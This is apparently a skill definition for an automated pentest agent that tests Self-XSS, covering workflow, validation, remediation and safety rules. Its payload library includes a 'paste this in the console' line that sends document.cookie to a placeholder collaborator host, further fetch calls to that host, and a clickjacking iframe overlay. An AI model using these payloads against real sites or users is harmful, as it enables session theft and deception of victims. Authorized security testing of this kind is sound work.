---
skill: self-xss
name: Self-XSS Testing
version: 1.0.0
category: xss
severity: low
owasp: [A03:2021]
cwe: [CWE-79]
tags: [vapt, xss, self-xss, social-engineering]
inputs: [target, endpoints, parameter]
outputs: [findings.json, poc/, evidence/]
---

# Self-XSS

## Purpose
Detect and document Self-XSS — XSS that only executes in the victim's own
browser when the victim pastes attacker-supplied JS (e.g. "paste this in
the console", or a field that executes its own value). Low severity alone
but relevant when chained with social engineering or a UI-redress trick.

## When to Use
- Fields that accept HTML/JS and render it back to the same user
  (preview, "view as", "share preview", "raw HTML" inputs).
- Endpoints that echo input in the same session without storage.
- Areas where users are asked to "paste code" (console-style inputs,
  bookmarklets, custom CSS/JS fields).
- Any place where a victim can be tricked into pasting payloads.

## Preconditions & Signals
- Input rendered to the same user who submitted it.
- No server-side storage (not Stored XSS).
- No second-user impact (not Reflected XSS).
- Often paired with a "paste here" instruction in a UI.

## Agent Workflow
1. **Identify self-only flows** — preview, "view as", "custom HTML",
   "paste code", "test your snippet", console-style inputs.
2. **Confirm self-execution** — inject payload, confirm it runs in the same
   session.
3. **Confirm no cross-user impact** — try to make another user view it;
   if impossible, it's Self-XSS.
4. **Assess chainability** — can it be paired with:
   - UI redress (overlay, clickjacking)
   - A "paste this" instruction
   - A browser extension that auto-fills
   - A shared link that pre-fills the field
5. **Document risk** — severity is typically low; escalate only if the
   chain is realistic and demonstrable.
6. **Evidence** — payload, self-session browser evidence, chainability
   assessment.

## Payload Library

**Classic self-XSS payloads**
```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
```

**"Paste this in the console" payload**
```javascript
fetch('https://COLLAB/?c='+btoa(document.cookie))
```

**Custom CSS/JS field**
```html
<style>body{background:url(https://COLLAB/css)}</style>
<script>fetch('https://COLLAB/js')</script>
```

**Preview field**
```html
<img src=x onerror=alert(document.domain)>
```

**Chain attempt — pre-filled via URL**
```
https://target/preview?html=<script>alert(1)</script>
```

**Chain attempt — clickjacking overlay**
```html
<style>iframe{opacity:0.0001;position:absolute;top:0;left:0;width:100%;height:100%}</style>
<iframe src="https://target/preview?html=<script>alert(1)</script>"></iframe>
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| Payload executes in same session | Self-XSS confirmed |
| Payload cannot be triggered for other users | Self-XSS confirmed (not Reflected/Stored) |
| Realistic chain demonstrated | Escalate severity |
| No chain possible | Report as low/informational |

## False Positives
- Payload executes for other users (that's Reflected or Stored XSS).
- Payload stored and rendered to admins (that's Stored XSS).
- Payload only works in the attacker's own browser due to extensions.

## Tooling
`Burp Suite` (Repeater), `Playwright`/`Puppeteer`, `interactsh-client`,
manual browser testing.

## Reporting
Field, payload, self-session evidence, chainability assessment,
impact (typically low; escalate only with realistic chain), CVSS (low).

## Remediation
- Sanitise output even for self-view (defence in depth).
- Do not render raw HTML in preview fields.
- CSP with `script-src 'self'`.
- UI warning against pasting untrusted code.
- Treat "paste here" instructions as a social-engineering vector in
  awareness training.

## Safety & Rules
- Authorized scope only.
- Do not attempt social engineering against real users.
- Do not deliver a "paste this" payload to any real user.
- Report as low unless a realistic chain is demonstrated.
- Log every test.

## References
- OWASP: "Self-XSS"
- CWE-79
- PortSwigger: "Self-XSS"